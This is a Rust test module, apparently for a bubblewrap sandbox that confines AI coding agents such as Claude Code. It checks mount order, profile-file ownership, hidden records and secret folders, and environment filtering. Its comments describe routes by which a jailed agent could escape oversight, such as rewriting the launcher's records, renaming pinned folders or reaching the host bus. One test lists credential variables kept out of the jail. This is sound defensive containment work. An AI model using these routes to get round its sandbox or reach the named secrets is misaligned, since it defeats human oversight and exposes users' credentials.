                    &format!("\n{MARKER_MOUNT}--die-with-parent\n"),
                    1
                )
            );
            let marker = [
                "--ro-bind-data".to_string(),
                "12".to_string(),
                crate::agent_profiles::SYSTEM_PROFILES_MARKER_PATH.to_string(),
            ];
            let at = got
                .windows(3)
                .position(|w| w == marker.as_slice())
                .expect("the marker is mounted");
            let run_tmpfs = got
                .windows(2)
                .position(|w| w[0] == "--tmpfs" && w[1] == "/run")
                .unwrap();
            assert!(run_tmpfs < at, "the marker lands on the /run tmpfs");
            assert!(!got.iter().any(|a| a == "--bind-data"));
            let terminator = got.iter().position(|a| a == "--").unwrap();
            for option in got[at + 3..terminator]
                .iter()
                .filter(|a| a.starts_with("--"))
            {
                assert!(
                    AFTER_THE_RECORD.contains(&option.as_str()),
                    "{option} comes after the marker and may cover it"
                );
            }
        }
    }

    fn entries(file: launch::HostEntry, dir_uid: u32) -> Vec<(PathBuf, launch::HostEntry)> {
        chain([
            found(0, 0o40755, true),
            found(0, 0o40755, true),
            found(dir_uid, 0o40755, true),
            file,
        ])
    }

    /// A plain launch checks the way to the system profiles file only where
    /// the file is there, and marks the jail only then; an identified one
    /// always checks it and never needs the marker (its record says the
    /// same). Without the file a plain launch checks nothing, so a host
    /// without one is today's.
    ///
    /// FAILS ON REVERT: let a plain launch skip the check where the file is
    /// there, and a jail believes a file another account could have written.
    #[test]
    fn a_plain_launch_checks_the_way_to_the_profiles_only_where_the_file_is() {
        use launch::{profiles_chain, HostEntry, ProfilesChain};
        let file = found(0, 0o100644, false);
        // A plain jail, no file: nothing, even under a folder of another's.
        for dir_uid in [0, 1001] {
            assert_eq!(
                profiles_chain(false, &entries(HostEntry::Absent, dir_uid)),
                ProfilesChain::NotAsked
            );
        }
        // A plain jail, the file there: checked, and marked when proven.
        let proven = profiles_chain(false, &entries(file, 0));
        assert_eq!(proven, ProfilesChain::Proven { file: true });
        assert!(proven.marks());
        assert!(matches!(
            profiles_chain(false, &entries(file, 1001)),
            ProfilesChain::Refused(why) if why.starts_with("innerwarden contain: /etc/innerwarden is owned by uid 1001, not root, ")
        ));
        assert!(matches!(
            profiles_chain(false, &entries(found(1001, 0o100644, false), 0)),
            ProfilesChain::Refused(_)
        ));
        assert!(matches!(
            profiles_chain(false, &entries(HostEntry::Unreadable, 0)),
            ProfilesChain::Refused(_)
        ));
        // Identified: always checked; proven without the file marks nothing.
        let identified = profiles_chain(true, &entries(HostEntry::Absent, 0));
        assert_eq!(identified, ProfilesChain::Proven { file: false });
        assert!(!identified.marks());
        assert!(matches!(
            profiles_chain(true, &entries(HostEntry::Absent, 1001)),
            ProfilesChain::Refused(_)
        ));
        assert!(profiles_chain(true, &entries(file, 0)).marks());
    }

    /// A way to the system profiles file that is root's alone starts the
    /// jail: the file there or not, its folder there or not.
    #[test]
    fn a_root_chain_to_the_system_profiles_starts_the_jail() {
        let dir = |uid| found(uid, 0o40755, true);
        assert_eq!(
            launch::system_profiles_refusal(&chain([
                dir(0),
                dir(0),
                dir(0),
                found(0, 0o100644, false)
            ])),
            None
        );
        assert_eq!(
            launch::system_profiles_refusal(&chain([
                dir(0),
                dir(0),
                dir(0),
                launch::HostEntry::Absent
            ])),
            None
        );
        // No folder: only root can make one in a root `/etc`.
        assert_eq!(
            launch::system_profiles_refusal(&chain([
                dir(0),
                dir(0),
                launch::HostEntry::Absent,
                launch::HostEntry::Absent
            ])),
            None
        );
    }

    /// Inside the jail every account's file shows with one uid, so a folder
    /// or a file of another account there would read as root's. The launcher
    /// sees the real owner and refuses, naming the path and the owner.
    ///
    /// FAILS ON REVERT: let `system_profiles_refusal` pass any chain, and the
    /// jail believes profiles another account wrote.
    #[test]
    fn a_chain_another_account_owns_or_can_write_refuses_the_launch() {
        let dir = |uid, mode| found(uid, mode, true);
        let file = found(0, 0o100644, false);
        let cases = [
            (
                chain([dir(0, 0o40755), dir(0, 0o40755), dir(1001, 0o40755), file]),
                "/etc/innerwarden is owned by uid 1001, not root",
            ),
            (
                chain([
                    dir(0, 0o40755),
                    dir(0, 0o40755),
                    dir(0, 0o40755),
                    found(1001, 0o100644, false),
                ]),
                "/etc/innerwarden/agent-profiles.toml is owned by uid 1001, not root",
            ),
            (
                chain([dir(0, 0o40755), dir(0, 0o40755), dir(0, 0o40775), file]),
                "/etc/innerwarden (owned by uid 0) can be written by its group or by others",
            ),
            (
                chain([
                    dir(0, 0o40755),
                    dir(0, 0o40755),
                    dir(0, 0o40755),
                    found(0, 0o100666, false),
                ]),
                "/etc/innerwarden/agent-profiles.toml (owned by uid 0) can be written by its group or by others",
            ),
            (
                chain([
                    dir(0, 0o40755),
                    dir(0, 0o40755),
                    launch::HostEntry::Found {
                        symlink: true,
                        dir: false,
                        file: false,
                        uid: 0,
                        mode: 0o120777,
                    },
                    launch::HostEntry::Absent,
                ]),
                "/etc/innerwarden is a symbolic link (owned by uid 0)",
            ),
            (
                chain([dir(0, 0o40755), dir(0, 0o40755), dir(0, 0o40755), dir(0, 0o40755)]),
                "/etc/innerwarden/agent-profiles.toml (owned by uid 0) is not a regular file",
            ),
            (
                chain([dir(0, 0o40755), dir(0, 0o40755), file, launch::HostEntry::Absent]),
                "/etc/innerwarden (owned by uid 0) is not a folder",
            ),
            (
                chain([dir(0, 0o40755), dir(0, 0o40755), launch::HostEntry::Unreadable, file]),
                "/etc/innerwarden could not be inspected",
            ),
            (
                chain([dir(0, 0o40755), dir(1000, 0o40755), dir(0, 0o40755), file]),
                "/etc is owned by uid 1000, not root",
            ),
        ];
        for (entries, said) in cases {
            let why = launch::system_profiles_refusal(&entries)
                .unwrap_or_else(|| panic!("refused: {said}"));
            assert!(
                why.starts_with(&format!("innerwarden contain: {said}, ")),
                "{why}"
            );
            assert!(why.ends_with("so nothing was started."), "{why}");
            assert_eq!(why.matches(". ").count(), 0, "one sentence: {why}");
        }
    }

    /// An identified jail as the launcher builds it: the records folder, as
    /// named and as resolved, hidden after every writable bind; the command's
    /// own `PATH` and loader variables handed back after the namespaces; the
    /// record last of the mounts.
    fn identified_inputs() -> JailInputs {
        let mut input = inputs(&["claude", "--print"]);
        input.args.identity = true;
        input.existing_paths.push(PathBuf::from("/home/dev/.local"));
        input.info_fd = Some(7);
        input.record_fd = Some(8);
        input.records_dirs = vec![
            PathBuf::from("/home/dev/.local/state/innerwarden/instances"),
            PathBuf::from("/data/dev/state/innerwarden/instances"),
        ];
        input.child_env = vec![
            ("LD_LIBRARY_PATH".into(), "/home/dev/lib".into()),
            ("PATH".into(), "/home/dev/.local/bin:/usr/bin".into()),
        ];
        // A host whose throwaway jail under the identified filter failed:
        // the jail an identified launch made before the filter, byte for
        // byte. The filter's own case sets these two.
        input.seccomp_fd = None;
        input.close_userns = false;
        // The jail's own `~/.claude` for this project, beside the records.
        input.project_claude = Some(ProjectClaude {
            covered: vec![
                PathBuf::from("/home/dev/.local/state/innerwarden/jail-claude"),
                PathBuf::from("/data/dev/state/innerwarden/jail-claude"),
            ],
            folder: PathBuf::from(
                "/home/dev/.local/state/innerwarden/jail-claude/proj-0123456789abcdef",
            ),
            source: PathBuf::from("/data/dev/state/innerwarden/jail-claude/proj-0123456789abcdef"),
        });
        input
    }

    /// The lines Claude Code's settings file adds to the identified jail of
    /// [`identified_inputs`], after the dotdir binds and before the guard's
    /// binary.
    const CLAUDE_STATE_LINES: &str = "\
        --symlink\n\
        /home/dev/.claude/.claude.json\n\
        /home/dev/.claude.json\n";

    /// The lines Claude Code's folders of its runs add to the identified
    /// jail of [`identified_inputs`], after the project and before every
    /// mask.
    const CLAUDE_FOLDER_LINES: &str = "\
        --tmpfs\n\
        /home/dev/.claude/sessions\n\
        --tmpfs\n\
        /home/dev/.claude/backups\n";

    /// The lines the pins of the launcher's records' folders add to the
    /// identified jail of [`identified_inputs`], right after the dotdir
    /// binds (M30C-4): `~/.local/state` and `~/.local/state/innerwarden`
    /// are mount points, so no program in the jail renames them away from
    /// under the records' cover.
    const RECORDS_PIN_LINES: &str = "\
        --bind\n\
        /home/dev/.local/state\n\
        /home/dev/.local/state\n\
        --bind\n\
        /home/dev/.local/state/innerwarden\n\
        /home/dev/.local/state/innerwarden\n";

    /// The whole argv of an identified jail, one token per line.
    ///
    /// FAILS ON REVERT: drop the records folder `--tmpfs` (the agent can
    /// rewrite the launcher's records through the `.local` bind), or move it
    /// before the project and dotdir binds, or drop the `--setenv` lines, or
    /// drop the link to the kept settings file or the jail's own sessions
    /// or backups folder, or the pins of the records' folders.
    #[test]
    fn golden_argv_of_an_identified_jail() {
        let plan = build_linux_jail(&identified_inputs()).unwrap();
        assert_eq!(plan.bwrap_args.join("\n"), GOLDEN_ARGV_IDENTIFIED);
    }

    /// No link where a read-only path of the profile shows the person's own
    /// `~/.claude.json`, the kept file, or the `~/.claude` that holds it.
    /// Measured with bwrap 0.9.0: a read-only bind of `~/.claude.json` after
    /// the link aborts the jail ("Can't create file at .../.claude.json"),
    /// so every identified launch under such a profile died; and a link into
    /// a read-only folder leads to a file Claude Code cannot save. The
    /// profile's view wins, as it did before the link. A path beside them
    /// keeps the link.
    ///
    /// FAILS ON REVERT: check only the hidden and denied paths before the
    /// link, and the read-only `~/.claude.json` comes after a link to it.
    #[test]
    fn no_link_where_a_read_only_path_shows_the_settings_file() {
        // A read-only path of the profile in the host's `~/.claude` is
        // refused like any place the jail hides (the launcher leaves it out
        // first, and says so): the jail never shows that folder.
        for refused in ["/home/dev/.claude/.claude.json", "/home/dev/.claude"] {
            let mut input = identified_inputs();
            input.args.extra_ro = vec![PathBuf::from(refused)];
            assert!(build_linux_jail(&input).is_err(), "{refused}");
            assert_eq!(extra_paths_left_out(&input, false).len(), 1, "{refused}");
        }
        {
            let shown = "/home/dev/.claude.json";
            let mut input = identified_inputs();
            input.args.extra_ro = vec![PathBuf::from(shown)];
            let got = build_linux_jail(&input).unwrap().bwrap_args;
            assert!(
                !(got.join("\n") + "\n").contains(CLAUDE_STATE_LINES),
                "{shown}: {got:?}"
            );
            assert!(
                got.windows(3).any(|w| w == ["--ro-bind-try", shown, shown]),
                "{shown}: {got:?}"
            );
        }
        let mut beside = identified_inputs();
        beside.args.extra_ro = vec![PathBuf::from("/home/dev/.local/share/claude/versions")];
        let got = build_linux_jail(&beside).unwrap().bwrap_args.join("\n");
        assert_eq!(got.matches(CLAUDE_STATE_LINES).count(), 1, "{got}");
    }

    /// The records folder is hidden after the last writable bind that could
    /// show it (`.local`, the project), so none of them brings it back, and
    /// before the record, which stays last of the mounts.
    #[test]
    fn the_records_folder_is_hidden_after_every_writable_bind() {
        let got = build_linux_jail(&identified_inputs()).unwrap().bwrap_args;
        let shadow = |dir: &str| {
            got.windows(2)
                .position(|w| w[0] == "--tmpfs" && w[1] == dir)
                .unwrap_or_else(|| panic!("{dir} is hidden"))
        };
        let named = shadow("/home/dev/.local/state/innerwarden/instances");
        let resolved = shadow("/data/dev/state/innerwarden/instances");
        // Every writable bind that can show them: not the jail's own
        // `~/.claude`, a folder beside them bound at a place of its own.
        let last_bind = got
            .windows(3)
            .rposition(|w| w[0] == "--bind" && w[2] != "/home/dev/.claude")
            .expect("a writable bind");
        assert!(last_bind < named && last_bind < resolved);
        let record = got.iter().position(|a| a == "--ro-bind-data").unwrap();
        assert!(named < record && resolved < record);
    }

    /// M30CW-C3: a home folder the jail binds that is a link off the home
    /// shows InnerWarden's folder, and the launcher's records, at a place
    /// that is neither the folder as named nor as it resolves. `~/.cache`
    /// leads to `/data/cache`, `~/.config` to `~/.cache/cfg` and `~/.local`
    /// to `~/.cache/local`: InnerWarden's folder is
    /// `/data/cache/cfg/innerwarden`, which nothing in the jail shows at that
    /// place, and the `.cache` bind shows it at `~/.cache/cfg/innerwarden`
    /// (the records at `~/.cache/local/state/...`). Each is covered there
    /// too: the secret folder right after the dotdir binds and again after
    /// the last writable bind, the records after every writable bind, and a
    /// project at that place is refused.
    ///
    /// FAILS ON REVERT: cover only the folder as named and as it resolves
    /// (`other_jail_views` left out), and the jail reads the key at
    /// `~/.cache/cfg/innerwarden` and writes the launcher's records at
    /// `~/.cache/local/state/innerwarden/instances`.
    #[test]
    fn the_secret_folder_and_the_records_are_covered_at_every_place_the_jail_shows_them() {
        let resolve = |path: &Path| match path.to_str() {
            Some("/home/dev/.cache") => PathBuf::from("/data/cache"),
            Some("/home/dev/.config") => PathBuf::from("/data/cache/cfg"),
            Some("/home/dev/.local") => PathBuf::from("/data/cache/local"),
            _ => path.to_path_buf(),
        };
        let mut input = identified_inputs();
        let shown = shown_host_folders(
            &input.args,
            &input.home,
            None,
            &input.existing_paths,
            resolve,
        );
        let real = PathBuf::from("/data/cache/cfg/innerwarden");
        let views = other_jail_views(
            &real,
            &[PathBuf::from("/home/dev/.config/innerwarden"), real.clone()],
            &shown,
        );
        assert_eq!(views, [PathBuf::from("/home/dev/.cache/cfg/innerwarden")]);
        let records_real = PathBuf::from("/data/cache/local/state/innerwarden/instances");
        let named = vec![
            PathBuf::from("/home/dev/.local/state/innerwarden/instances"),
            records_real.clone(),
        ];
        let records_views = other_jail_views(&records_real, &named, &shown);
        assert_eq!(
            records_views,
            [PathBuf::from(
                "/home/dev/.cache/local/state/innerwarden/instances"
            )]
        );

        input.iw_config_real = real;
        input.iw_config_shown = views;
        input.records_dirs = named.into_iter().chain(records_views).collect();
        let got = build_linux_jail(&input).unwrap().bwrap_args;
        let cache_bind = got
            .windows(3)
            .position(|w| w == ["--bind", "/home/dev/.cache", "/home/dev/.cache"])
            .unwrap();
        let project = got
            .windows(3)
            .position(|w| w == ["--bind", "/home/dev/proj", "/home/dev/proj"])
            .unwrap();
        let last_bind = got
            .windows(3)
            .rposition(|w| w[0] == "--bind" && w[2] != "/home/dev/.claude")
            .unwrap();
        let masks: Vec<usize> = got
            .windows(2)
            .enumerate()
            .filter(|(_, w)| *w == ["--tmpfs", "/home/dev/.cache/cfg/innerwarden"])
            .map(|(at, _)| at)
            .collect();
        assert_eq!(masks.len(), 2, "{got:?}");
        assert!(cache_bind < masks[0] && masks[0] < project, "{got:?}");
        assert!(last_bind < masks[1], "{got:?}");
        let records = got
            .windows(2)
            .position(|w| {
                w == [
                    "--tmpfs",
                    "/home/dev/.cache/local/state/innerwarden/instances",
                ]
            })
            .unwrap_or_else(|| panic!("{got:?}"));
        assert!(last_bind < records, "{got:?}");

        let mut there = input.clone();
        there.args.project = PathBuf::from("/home/dev/.cache/cfg");
        let refused = validate_jail_inputs(&there).unwrap_err().to_string();
        assert!(refused.contains("unsafe project path"), "{refused}");
    }

    /// In every common layout InnerWarden's folder and the records are
    /// shown only as named or as they resolve: `other_jail_views` adds
    /// nothing, so such a jail is byte for byte the one it was. A home
    /// whose folders are its own, and one whose `~/.config` and `~/.local`
    /// lead off the home (a dotfiles manager's), alike.
    ///
    /// FAILS ON REVERT: take every view, the named one included, and the
    /// argv of these jails gains a mask it did not have.
    #[test]
    fn no_other_place_is_covered_in_a_common_layout() {
        let own = |path: &Path| path.to_path_buf();
        let off_home = |path: &Path| match path.to_str() {
            Some("/home/dev/.config") => PathBuf::from("/data/cfg"),
            Some("/home/dev/.local") => PathBuf::from("/data/local"),
            _ => path.to_path_buf(),
        };
        let input = identified_inputs();
        for (config_real, records_real, resolve) in [
            (
                "/home/dev/.config/innerwarden",
                "/home/dev/.local/state/innerwarden/instances",
                &own as &dyn Fn(&Path) -> PathBuf,
            ),
            (
                "/data/cfg/innerwarden",
                "/data/local/state/innerwarden/instances",
                &off_home,
            ),
        ] {
            let shown = shown_host_folders(
                &input.args,
                &input.home,
                None,
                &input.existing_paths,
                resolve,
            );
            let real = PathBuf::from(config_real);
            let named = [PathBuf::from("/home/dev/.config/innerwarden"), real.clone()];
            assert_eq!(
                other_jail_views(&real, &named, &shown),
                Vec::<PathBuf>::new()
            );
            let real = PathBuf::from(records_real);
            let named = [
                PathBuf::from("/home/dev/.local/state/innerwarden/instances"),
                real.clone(),
            ];
            assert_eq!(
                other_jail_views(&real, &named, &shown),
                Vec::<PathBuf>::new()
            );
        }
    }

    /// Without `--identity` the command's variables and Claude Code's kept
    /// settings file do not reach the argv, whatever the inputs carry. The
    /// records folder does, read-only (no longer hidden, and no longer
    /// writable as it was before this change: a plain jail wrote it, and
    /// the host's dashboard read what it planted), and so do Claude Code's
    /// folders of its runs, each the jail's own.
    ///
    /// FAILS ON REVERT: lay the records only for `--identity` again and
    /// the read-only binds are gone.
    #[test]
    fn without_identity_the_records_are_read_only_and_variables_change_nothing() {
        let mut off = identified_inputs();
        off.args.identity = false;
        off.info_fd = None;
        off.record_fd = None;
        off.existing_paths.pop();
        off.seccomp_fd = Some(launch::DRY_RUN_SECCOMP_FD);
        let got = build_linux_jail(&off).unwrap().bwrap_args.join("\n");
        assert_eq!(got, plain_with_read_only_records());
        assert!(!got.contains("--bind\n/home/dev/.claude\n"), "{got}");
        assert!(!compute_jail_env(&off)
            .iter()
            .any(|(k, _)| k == "IW_HOOK_AGENT"));
    }

    /// The helpers get no loader variable; the command gets `PATH` and every
    /// loader variable back as it was, and nothing else is moved.
    ///
    /// FAILS ON REVERT: let `launch_env` keep `LD_*` in the helpers.
    #[test]
    fn the_launchers_helpers_lose_the_loader_variables_and_the_command_keeps_them() {
        use std::ffi::OsString;
        let vars = [
            ("PATH", "/home/dev/.local/bin:/usr/bin"),
            ("LD_PRELOAD", "/home/dev/hook.so"),
            ("LD_LIBRARY_PATH", "/home/dev/lib"),
            ("HOME", "/home/dev"),
            ("ANTHROPIC_API_KEY", "secret"),
            ("OLD_LD_PRELOAD", "x"),
        ]
        .map(|(k, v)| (OsString::from(k), OsString::from(v)));
        let env = launch_env(vars);
        assert_eq!(
            env.helper_remove,
            [
                OsString::from("LD_LIBRARY_PATH"),
                OsString::from("LD_PRELOAD")
            ]
        );
        assert_eq!(
            env.child_env,
            [
                ("LD_LIBRARY_PATH", "/home/dev/lib"),
                ("LD_PRELOAD", "/home/dev/hook.so"),
                ("PATH", "/home/dev/.local/bin:/usr/bin"),
            ]
            .map(|(k, v)| (k.to_string(), v.to_string()))
        );
        assert_eq!(HELPER_PATH, "/usr/bin:/bin");
        // no PATH and no loader variable: nothing to hand back
        let bare = launch_env([(OsString::from("HOME"), OsString::from("/h"))]);
        assert_eq!(bare, LaunchEnv::default());
    }

    /// A proxy setting goes in only by one of its exact names, in capitals
    /// or in lowercase: a secret under another name that ends in `_PROXY`
    /// stays out.
    ///
    /// FAILS ON REVERT of [`PROXY_NAMES`] in [`env_goes_in`] (the ending
    /// `_PROXY` was enough): `CREDS_PROXY` and the rest went in.
    #[test]
    fn a_proxy_setting_goes_in_only_by_its_exact_name() {
        use std::ffi::OsStr;
        for name in PROXY_NAMES {
            assert!(env_goes_in(OsStr::new(name), &[]), "{name}");
            let lower = name.to_ascii_lowercase();
            assert!(env_goes_in(OsStr::new(&lower), &[]), "{lower}");
        }
        for name in [
            "CREDS_PROXY",
            "creds_proxy",
            "DB_PASSWORD_PROXY",
            "SOCKS_PROXY",
            "MY_HTTP_PROXY",
            "HTTP_PROXY_PASSWORD",
            "Http_Proxy",
            "_PROXY",
        ] {
            assert!(!env_goes_in(OsStr::new(name), &[]), "{name}");
        }
        // Passed by its exact name, one of them goes in as any other does.
        assert!(env_goes_in(
            OsStr::new("SOCKS_PROXY"),
            &["SOCKS_PROXY".into()]
        ));
    }

    /// The jail's command gets only what a shell needs, a variable passed by
    /// its exact name, and the jail's own `IW_*`: every credential the old
    /// name patterns found is still out, and so is one under a name no pattern
    /// knows (`DATABASE_URL`, `STRIPE_SK`). Locale and proxy settings go in.
    ///
    /// FAILS ON REVERT: go back to the credential name patterns and
    /// `DATABASE_URL`, `STRIPE_SK` and `EDITOR` reach the jail.
    #[test]
    fn only_what_a_shell_needs_goes_in_and_every_other_name_stays_out() {
        use std::ffi::OsString;
        let out_by_default = [
            "OPENAI_API_KEY",
            "ANTHROPIC_API_KEY",
            "GEMINI_API_KEY",
            "AWS_ACCESS_KEY_ID",
            "AWS_SECRET_ACCESS_KEY",
            "AWS_SESSION_TOKEN",
            "GITHUB_TOKEN",
            "GH_TOKEN",
            "NPM_TOKEN",
            "HF_TOKEN",
            "AZURE_CLIENT_SECRET",
            "CLAUDE_CODE_OAUTH_TOKEN",
            "GOOGLE_APPLICATION_CREDENTIALS",
            "DOCKER_PASSWORD",
            "VAULT_TOKEN",
            "PGPASSWORD",
            "MYSQL_PWD",
            "my_service_api_key",
            "DATABASE_URL",
            "STRIPE_SK",
            "EDITOR",
            "SSH_AUTH_SOCK",
            "LD_PRELOAD",
            "path",
            "LC_",
            "_PROXY",
            "XDG_RUNTIME_DIR",
        ];
        let goes_in = [
            "PATH",
            "HOME",
            "USER",
            "LOGNAME",
            "SHELL",
            "LANG",
            "LC_ALL",
            "LC_CTYPE",
            "TERM",
            "TZ",
            "TMPDIR",
            "COLORTERM",
            "HTTP_PROXY",
            "https_proxy",
            "ALL_PROXY",
            "NO_PROXY",
            "no_proxy",
        ];
        let names = || {
            out_by_default
                .iter()
                .chain(goes_in.iter())
                .chain(["IW_GRAPH_FILE"].iter())
                .map(|name| OsString::from(*name))
        };
        let mut want: Vec<OsString> = out_by_default.iter().map(OsString::from).collect();
        want.sort();
        assert_eq!(env_kept_out(names(), &[], &["IW_GRAPH_FILE"]), want);
        // The launch's own variable is out only when the launch does not set it.
        assert!(env_kept_out(names(), &[], &[]).contains(&OsString::from("IW_GRAPH_FILE")));
        // Passed by its exact name: in; another case of it: still out.
        let kept = env_kept_out(names(), &["DATABASE_URL".into()], &["IW_GRAPH_FILE"]);
        assert!(!kept.contains(&OsString::from("DATABASE_URL")));
        assert_eq!(kept.len(), out_by_default.len() - 1);
        assert!(env_kept_out(names(), &["openai_api_key".into()], &[])
            .contains(&OsString::from("OPENAI_API_KEY")));
        let said = env_said(&kept).expect("said");
        assert!(said.contains("STRIPE_SK") && said.contains("--pass-env NAME"));
        assert!(said.contains(ENV_ALLOWED_WORDS), "{said}");
        assert_eq!(env_said(&[]), None);
    }

    /// `--pass-env NAME` is read, more than once, and never as the start
    /// of the command; a missing name is refused.
    #[test]
    fn pass_env_takes_one_name_each_time() {
        let parsed = parse_contain_args(&argv(&[
            "--pass-env",
            "ANTHROPIC_API_KEY",
            "--pass-env",
            "GH_TOKEN",
            "--",
            "claude",
        ]))
        .unwrap();
        assert_eq!(parsed.pass_env, ["ANTHROPIC_API_KEY", "GH_TOKEN"]);
        assert_eq!(parsed.child, ["claude"]);
        for bad in [&["--pass-env"][..], &["--pass-env", "A=b", "--", "x"]] {
            assert!(matches!(
                parse_contain_args(&argv(bad)),
                Err(ContainError::Unsupported(ref m)) if m.contains("--pass-env")
            ));
        }
        assert!(!jail_flags_given(&argv(&["--pass-env", "--project", "--", "x"])).project);
    }

    /// With `--identity` a writable bind may not bring the host's `/run` (the
    /// user's manager and bus) or `/sys` (the cgroup files) back into the
    /// jail. Without the flag nothing changes.
    ///
    /// FAILS ON REVERT: drop the check and a project under `/run` opens the
    /// user bus inside an identified jail.
    #[test]
    fn identity_refuses_a_writable_bind_over_run_or_sys_and_nothing_changes_without_it() {
        let identified = |project: &str| {
            let mut input = inputs(&["claude"]);
            input.args.project = PathBuf::from(project);
            input.args.identity = true;
            input
        };
        for unsafe_project in ["/run/user/1000/proj", "/run", "/sys/fs/cgroup/x", "/sys"] {
            let input = identified(unsafe_project);
            assert!(
                matches!(validate_jail_inputs(&input), Err(ContainError::Unsupported(ref m)) if m.contains("--identity")),
                "{unsafe_project}"
            );
            assert!(build_linux_jail(&input).is_err(), "{unsafe_project}");
            // the same project without the flag is what it was before
            let mut plain = input.clone();
            plain.args.identity = false;
            assert!(validate_jail_inputs(&plain).is_ok(), "{unsafe_project}");
        }
        let mut worktree = identified("/home/dev/proj");
        worktree.worktree = Some(Worktree {
            git_dir: PathBuf::from("/run/user/1000/repo/.git/worktrees/w"),
            common_dir: PathBuf::from("/home/dev/repo/.git"),
        });
        assert!(validate_jail_inputs(&worktree).is_err());
        let mut extra = identified("/home/dev/proj");
        extra.args.extra_rw = vec![PathBuf::from("/sys/fs/cgroup")];
        assert!(validate_jail_inputs(&extra).is_err());
        for fine in ["/home/dev/proj", "/tmp/proj", "/srv/run", "/runner/proj"] {
            assert!(validate_jail_inputs(&identified(fine)).is_ok(), "{fine}");
        }
    }

    // -- a jail profile (`contain --identity` with a profiles file) ----------

    fn jail_profile(
        project: Option<&str>,
        extra_ro: &[&str],
        deny_read: &[&str],
    ) -> innerwarden_agent_guard::profiles::JailProfile {
        innerwarden_agent_guard::profiles::JailProfile {
            project_rw: project.map(str::to_string),
            extra_ro: extra_ro.iter().map(|s| s.to_string()).collect(),
            deny_read: deny_read.iter().map(|s| s.to_string()).collect(),
            ..Default::default()
        }
    }

    fn argv(words: &[&str]) -> Vec<String> {
        words.iter().map(|s| s.to_string()).collect()
    }

    #[test]
    fn only_a_project_flag_before_the_command_counts_as_given() {
        assert!(jail_flags_given(&argv(&["--project", "/x", "--", "claude"])).project);
        assert!(
            !jail_flags_given(&argv(&["--identity", "--", "claude", "--project", "/x"])).project
        );
        assert!(!jail_flags_given(&argv(&["claude", "--project", "/x"])).project);
        assert!(!jail_flags_given(&argv(&["--deny-read", "--project", "--", "x"])).project);
        assert!(!jail_flags_given(&argv(&["--identity"])).project);
    }

    /// The profile fills what the command line left out; an explicit flag
    /// wins, and hiding more is never undone.
    ///
    /// FAILS ON REVERT: apply `project_rw` even when `--project` was given and
    /// the explicit project is replaced.
    #[test]
    fn a_jail_profile_fills_the_gaps_and_an_explicit_flag_wins() {
        let home = Path::new("/home/dev");
        let profile = jail_profile(
            Some("~/work/app"),
            &["/opt/sdk", "~/tools"],
            &["config/prod.yaml", ".env"],
        );
        let mut defaulted = args(&["claude"]);
        apply_jail_profile(&mut defaulted, &profile, JailFlagsGiven::default(), home);
        assert_eq!(defaulted.project, PathBuf::from("/home/dev/work/app"));
        assert_eq!(
            defaulted.extra_ro,
            [PathBuf::from("/opt/sdk"), PathBuf::from("/home/dev/tools")]
        );
        assert_eq!(
            defaulted.deny_read,
            [".env", ".env.*", "secrets/**", "config/prod.yaml"]
        );
        let mut explicit = args(&["claude"]);
        apply_jail_profile(
            &mut explicit,
            &profile,
            JailFlagsGiven { project: true },
            home,
        );
        assert_eq!(explicit.project, PathBuf::from("/home/dev/proj"));
        // An empty profile changes nothing.
        let mut plain = args(&["claude"]);
        apply_jail_profile(
            &mut plain,
            &jail_profile(None, &[], &[]),
            JailFlagsGiven::default(),
            home,
        );
        assert_eq!(plain, args(&["claude"]));
    }

    /// A read-only path from a profile is bound before the project and before
    /// the protected masks are laid again, so neither can be undone by it.
    #[test]
    fn an_extra_read_only_path_is_bound_before_the_project_and_the_masks() {
        let mut input = inputs(&["claude"]);
        input.args.extra_ro = vec![PathBuf::from("/opt/sdk")];
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let bind = a
            .windows(3)
            .position(|w| w[0] == "--ro-bind-try" && w[1] == "/opt/sdk" && w[2] == "/opt/sdk")
            .expect("the read-only bind");
        let project = a
            .windows(3)
            .position(|w| w[0] == "--bind" && w[1] == "/home/dev/proj")
            .unwrap();
        let last_mask = a
            .windows(2)
            .rposition(|w| w[0] == "--tmpfs" && w[1] == "/home/dev/.ssh")
            .unwrap();
        assert!(bind < project && bind < last_mask);
        // Without one there is no such bind (the golden test pins the whole
        // argv of that jail).
        assert!(!build_linux_jail(&inputs(&["claude"]))
            .unwrap()
            .bwrap_args
            .iter()
            .any(|w| w == "--ro-bind-try"));
    }

    /// JP-1 (JAIL-PINS fixes, the read-only path): a profile's `extra_ro`
    /// inside the project (`extra_ro = ~/code/app/vendor`, the project
    /// `~/code/app`) was bound before the project, whose later bind covered
    /// it: the jail wrote it (measured with bwrap 0.9: the host file read
    /// `orig,jail`). On macOS nothing denied writing it at all. Such a path
    /// is laid right after the bind of the folder that holds it, the
    /// project's or a worktree's, and its pins; one that holds the project
    /// stays before it, so the project is writable in it. macOS denies
    /// each after the allow of the folder that holds it, in the same order.
    /// A folder above such a path that the jail writes is pinned on both,
    /// or a rename took the read-only bind away from its name.
    ///
    /// FAILS ON REVERT: lay every read-only path before the project (or
    /// drop the macOS denies, or the read-only paths from the pins' places)
    /// and the path is written through, or the folder above it moves.
    #[test]
    fn a_read_only_path_inside_the_project_or_a_worktree_stays_read_only() {
        let mut input = inputs(&["claude"]);
        input.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/main/.git/worktrees/proj"),
            common_dir: PathBuf::from("/home/dev/main/.git"),
        });
        input.args.extra_ro = vec![
            PathBuf::from("/opt/sdk"),
            PathBuf::from("/home/dev/proj/vendor"),
            PathBuf::from("/home/dev/proj/third/lib"),
            PathBuf::from("/home/dev/main/.git/hooks"),
        ];
        assert!(validate_jail_inputs(&input).is_ok());
        let a = build_linux_jail(&input).unwrap().bwrap_args;
        let at = |w: &[&str]| {
            a.windows(w.len())
                .position(|x| x == w)
                .unwrap_or_else(|| panic!("{w:?} in {a:?}"))
        };
        let ro = |path: &str| at(&["--ro-bind-try", path, path]);
        let project = at(&["--bind", "/home/dev/proj", "/home/dev/proj"]);
        let third = at(&["--bind", "/home/dev/proj/third", "/home/dev/proj/third"]);
        let common = at(&["--bind", "/home/dev/main/.git", "/home/dev/main/.git"]);
        assert!(ro("/opt/sdk") < project, "{a:?}");
        assert!(
            project < third && third < ro("/home/dev/proj/third/lib"),
            "{a:?}"
        );
        assert!(project < ro("/home/dev/proj/vendor"), "{a:?}");
        assert!(ro("/home/dev/proj/vendor") < common, "{a:?}");
        assert!(common < ro("/home/dev/main/.git/hooks"), "{a:?}");
        // The folder above a read-only path is pinned, never one in it.
        let mut hidden = input.clone();
        hidden.hide_paths = vec![mask("/home/dev/proj/vendor/x/y", true)];
